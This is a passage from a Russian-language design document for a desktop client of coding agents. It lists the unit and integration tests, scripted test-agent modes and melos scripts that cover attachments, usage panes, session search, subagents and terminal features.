одобрением корня стоит, после ответа идёт без добавки ожидания` | A17 п. 6, R2 change `fix-usage-pane-live-cards` |
| `usage_budget_test.dart`, группа `ActiveSessionCubit: ключ кэша данных панели (D1, D9)` (D5, задача 2.5): `ответ на одобрение без новой ревизии usage меняет данные блока: интервал закрылся — Time перестал вычитать ожидание`; `фрагменты ответа при равных по значению ожиданиях данные панели не пересчитывают (D5)`; `ожидающее одобрение потомка корня не касается: данные панели не пересчитываются, тик остаётся`; `новое ожидание корня меняет ключ: данные пересчитаны, тик остановлен`; `смена списка ожиданий при том же статусе и тех же ожидающих одобрениях (закрылось одно из двух) меняет ключ` | A17 пп. 1, 6 |
| `presentation/usage_budget_tick_test.dart` (задача 2.5; тесты на реальных часах, метки одобрений ставит домен — отступление в `tasks.md` 2.5): `«Одобрение не откатывает время»: запрос одобрения корня останавливает тик, а Time не уменьшается (SMK-43)`; `«Одобрение не откатывает время»: ответ возобновляет тик без прыжка на длину ожидания`; `«Одобрение субагента»: ожидающее одобрение потомка тик не останавливает, Time идёт`; `«Одобрение субагента» при ожидании корня: тик стоит, пока ждёт корень, и возвращается после его ответа`; `«Отмена хода»: cancelling тикает до снимка turn, Time идёт, а не стоит на 3:00` | A17 п. 6, `AGENTS.md` §12 |

Сигнатуры файлов, лимиты и пометка «вне папки» проверяются тестами kit (§12.1.10,
`attachments/prompt_content_builder_test.dart`); app их не дублирует.

**Интеграционные тесты** (`apps/codelab_desktop/integration_test/`, macOS, scripted-агент из
`codelab_acp_testing`; во внешнем и во встроенном режиме, §9.12, задача 7.7):

* `app:prompt_attachments_flow_test.dart` (D-12). Нативные drag&drop и буфер ОС в
  `integration_test` не управляются, поэтому тест вызывает обработчик `composer-drop-zone` с
  путями, а вставку выполняет через тестовую реализацию `ClipboardAttachmentReader`, подменённую
  в scope зависимостей. Сценарии:
  1. агент с `image: true, embeddedContext: true`: перетащить `a.txt` и `shot.png` → два чипа →
     удалить `a.txt` → отправить → агент получил ровно `text`, `image` и `resource_link` на
     `shot.png`;
  2. агент без `image` и `embeddedContext`: вставить файл `b.txt` → чип «ссылка» → агент получил
     `resource_link`; вставка изображения без пути → уведомление, чипа нет;
  3. файл вне `cwd` → чип с «вне папки проекта»; «Отправить» открывает подтверждение; «Отмена» —
     агент ничего не получил, черновик на месте; «Отправить» — агент получил `resource_link`;
  4. во время хода промпт с вложением ставится в очередь, после хода агент получает вложение
     (совместно с R-18).
* `app:attach_ws_session_flow_test.dart` (после MVP, D-10, agent-core-architecture §17.6.16):
  CLI-клиент создаёт сессию у fake-агента по WebSocket и запускает ход; app находит сессию в
  сайдбаре, получает реплей и живые события; после хода промпт app виден CLI; сессия, занятая
  другим процессом, — баннер только чтения и кнопка «Fork»; «Rename», «Fork», «Rewind to here»
  (диалог со списком файлов) и панель веток работают через `SessionHandle`.
* `app:session_search_flow_test.dart` (новый, после MVP, D-17, §12.6.12): scripted-агент со
  120 сессиями в двух папках. Без `sessionSearch`: ввод `sso` → в сайдбаре только сессии с `sso`
  в заголовке, подпись `session-search-titles-only`; «Today» с фальшивыми часами — только
  сегодняшние; очистка — обычный список. С `sessionSearch`: агент получает один
  `_codelab/session/search` после склейки (не на каждую букву), строка со сниппетом, клик по
  сниппету открывает сессию и прокручивает к `recordId`; «All projects» → `session/list` без
  `cwd`, `scope: "all"`, открытие сессии другой папки — `session/load` с её `cwd`; ответ поиска,
  пришедший после смены текста, не показывается (DSK-22).
* `app:prompt_steer_flow_test.dart` (после MVP, C-03, agent-core-architecture §17.7.11):
  «Направить» в композере и в строке очереди шлёт `_codelab/session/steer`; пузырь с меткой «во
  время хода»; агент без capability — второй части кнопки нет; «Отправить сейчас» (R-18)
  по-прежнему отменяет ход (`app:prompt_queue_flow_test.dart` не меняется).
* `app:usage_display_flow_test.dart` (D-09; change `add-usage-extension`, задача 3.8):
  1. агент без расширения usage → `status-bar-usage` показывает «usage: —», стоимости и контекста
     нет; только scripted-агент (Dart-агент и встроенный агент объявляют `usage` всегда, тест
     помечен `skip` с причиной в имени);
  2. агент с расширением (режим `withUsage` scripted-агента; для `dart` и `embedded` — сценарий
     `integration_test/llm_scripts/with_usage.json`) присылает usage двух ходов → поле хода
     показывает второй ход, поле сессии — сумму; подсказка содержит пять счётчиков; контекст 85 %
     в тоне `warning`.
  Модульно — `usage_status_mapper_test.dart` (маппер), `active_session_status_bar_test.dart`
  (подписка `ActiveSessionCubit`), `presentation/session_status_bar_test.dart` (граф app на
  `FakeAcpTransport`).
* `app:usage_pane_flow_test.dart` (D-09, C-13; change `add-desktop-usage-pane`, задача 3.5;
  приёмка `release/*`). Сценарии разделены по агентам (решение пользователя Q12 (а)): scripted-агент
  не даёт журнала, а Dart-агент и встроенный в e2e не дают лимитов. Scripted `withUsageBudget`
  (`test:e2e:app:usage`) — клик по строке статуса открывает панель без журнала, после хода блок
  `Last turn` (`1 / 50`, `12.8k / 200.0k`, `$0.04 / $0.50`, `0:01 / 10:00`); Dart и встроенный с
  `withUsage` (`test:e2e:app:dart-agent`, `test:e2e:app:embedded`) — раскрытие хода до шагов,
  «Rebuild from log», экспорт CSV во временный каталог через шов порта
  (`E2eAgent.bootstrap(usageCsvSaver:)`). `This turn` и тик в e2e не проверяются — только
  widget-тестами (`usage_budget_tick_test.dart`). Модульно —
  `test/features/usage/application/` (маппер, подписи, правило обновления, CSV),
  `codelab_usage_pane_test.dart`, `test/features/usage/presentation/usage_pane_test.dart`.
* `app:transcript_rendering_flow_test.dart` (новый, D-06/D-07/D-08 сквозь весь стек): scripted
  агент стримит мысли, markdown с блоком кода и правку файла → блок мыслей свёрнут после конца,
  код подсвечен, diff показан и открывается полностью, одобрение правки показывает diff.
* Терминал (D-28) — тесты change `add-integrated-terminal` (`tasks.md`, итерации 1–3 и 2a): Cubit
  вкладок, панель в доке, клавиши и палитра (итерация 3, change `add-terminal-keys-and-isolate`), выход из app (итерация 2a, до 1.0); на устройстве —
  `integration_test/terminal_flow_test.dart` только в `release/*`.
* `app:workbench_layout_flow_test.dart` (новый, A13, шаги 0 и 6–6b): сайдбар группирует сессии по
  проекту и показывает «Pinned»; «Open to the side» открывает вторую панель сессии, третья заменяет
  не сфокусированную; панели Files и Plan показывают данные сессии в фокусе, Terminal — вкладки её проекта; при окне
  1200 px док выдвигается поверх ленты, split view недоступен (DSK-29).
* `app:navigation_flow_test.dart` (новый, A13): из рабочего места по сочетаниям и из палитры
  открываются файлы, поиск сессий, инспектор протокола, настройки и список сочетаний; Esc
  возвращает на исходную вкладку; при ожидающем одобрении вопрос агента ждёт в ленте (DSK-25).
* Панель Agents v1 (1.0, A15) — тесты итерации 5b change `add-subagents-and-tasks`: `session_subagents_test.dart`
  kit, widget-тесты панели app и `codelab_ui`; `app:agents_pane_flow_test.dart` — ребёнок с внуком и
  запрос внука: строки, «Go to approval», ответ в ленте, дерево шагов; только с Dart-агентом и встроенным
  агентом (`test:e2e:app:dart-agent`, `test:e2e:app:embedded`), scripted-агент его пропускает; на устройстве —
  только в `release/*` (D49 Т12 change).
* `app:subagent_board_flow_test.dart` (после MVP, D-25): scripted-агент с `subagentBoard` и
  `jobBoard` запускает ребёнка и фоновую команду → строки на вкладке «Agents»; «Open transcript»
  показывает реплей только для чтения, лента родителя не меняется; «Stop» и «Kill» шлют
  `_codelab/subagents/cancel` и `_codelab/jobs/kill`; агент без capability — вкладки нет.
* `app:turn_timeline_flow_test.dart` (после MVP, D-22, после `add-usage-extension`): шаги хода с
  usage, раскрытие шага и прокрутка ленты к вызову.
* Все существующие `app:*` (`permission_flow_test.dart`, `prompt_queue_flow_test.dart`,
  `plan_progress_checklist_flow_test.dart`, `multi_session_concurrency_flow_test.dart`,
  `open_project_flow_test.dart` и остальные) проходят без правок сценариев (DSK-17). Единственное
  изменение ожиданий — в `permission_flow_test.dart`: карточка одобрения правки показывает
  предпросмотр `AcpDiffView` (ключ `diff-open-full-<id>`, строки `+`/`−`) вместо текстового
  `diffSummary`; шаги сценария и проверки кнопок не меняются.

**Scripted-агент `codelab_acp_testing`.** Новые режимы для тестов этого раздела:

* настраиваемые `promptCapabilities` (`image`, `embeddedContext`, `audio`) в ответе `initialize`;
* запись полученных `ContentBlock` каждого `session/prompt`, чтобы тест проверял точный состав
  блоков (сценарии `prompt_attachments_flow_test.dart`);
* отказ `-32602` на промпт с `resource_link` (проверка повтора с путями текстом, §12.1.7, шаг 5);
* usage уведомлением `_codelab/session/usage` — режим `withUsage` (`with_usage`) scripted-агента
  (change `add-usage-extension`, задача 3.9, тест 3.5 `codelab_acp_testing/test/usage_agent_test.dart`):
  объявляет `usage` и шлёт снимки `step` и `turn` до ответа только клиенту, объявившему `usage`;
* бюджет хода — отдельный режим `withUsageBudget` (`with_usage_budget`; change
  `add-desktop-usage-pane`, D12, задача 2.4, тест `codelab_acp_testing/test/usage_budget_agent_test.dart`):
  `withUsage` плюс поле `budget` в снимках `step` и `turn` для `app:usage_pane_flow_test.dart`.
  `withUsage` не меняется: его числа закреплены тестами CLI и app;
* стрим мыслей, markdown с оградой и правки с `content` типа `diff` по сценарию из фикстуры
  (`transcript_rendering_flow_test.dart`).

**Скрипты melos** (в корневом `pubspec.yaml`, как остальные `test:e2e:app:*`, §9.5):
`test:e2e:app:attachments` (`prompt_attachments_flow_test.dart`), `test:e2e:app:usage`
(`usage_display_flow_test.dart`), `test:e2e:app:transcript-rendering`
(`transcript_rendering_flow_test.dart`).

---

← [12.2. CLI: отображение и ввод](12-2-cli-display-and-input.md) · [Оглавление](../dart-agent-and-clients.md) · [12.4. Первый запуск и настройки](12-4-first-run-and-settings.md) →
